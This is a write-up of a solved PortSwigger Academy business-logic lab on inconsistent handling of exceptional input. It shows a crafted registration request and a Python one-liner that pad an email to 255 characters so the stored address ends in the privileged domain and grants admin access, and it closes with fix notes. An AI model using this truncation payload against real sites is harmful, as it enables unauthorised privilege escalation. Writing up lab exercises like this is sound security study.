# Lab 06 — Inconsistent handling of exceptional input

![Status: Solved](../../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../../assets/badges/Difficulty-Practitioner.svg)

[Italiano](../../business-logic/06-inconsistent-handling-of-exceptional-input.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | — |
| **Session note** | Email truncation at 255 chars (238 + 17) — minimal hint |
| **Tool** | Burp Suite Community (Repeater, Email client) |
| **Class** | Input Truncation / Logic Flaw (CWE-20, CWE-840) |

## Summary

At registration the confirmation email went to the full address, but the
site only saved the first 255 characters. I used a prefix of `255 - 17 =
238` characters followed by `@dontwannacry.com.<your-subdomain>`: the
confirmation came to me, but the saved email ended with `@dontwannacry.com`
and gave me admin permissions.

## Mechanism & Attack

- **Observation:** a very long email before the `@` gave no error, but in the profile it
  showed up cut at **255 characters**.
- **Setup:** I counted `@dontwannacry.com` (17 chars), made the prefix of `238` chars
  (`255 - 17`) and added my mail subdomain to receive the confirmation link.

```http
POST /register HTTP/2
Host: <lab-id>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=test&email=<238x 'a'>%40dontwannacry.com.<subdomain>&password=test

# Payload generator (paste into Repeater):
# python3 -c 'print("a"*238 + "@dontwannacry.com.<subdomain>")'
# Stored value (255 chars): <238x 'a'>@dontwannacry.com
```

## Prevention & VDP Notes

- Don't stop at the `200`/`302` of the `POST`: always look at the **saved**
  value (`GET` profile/API) and try length limits in Repeater (`> 100 / 255
  / 320`).
- **Fix:** reject input that is too long instead of cutting it, and give
  permissions with roles on the server, never by looking at how the email
  ends.
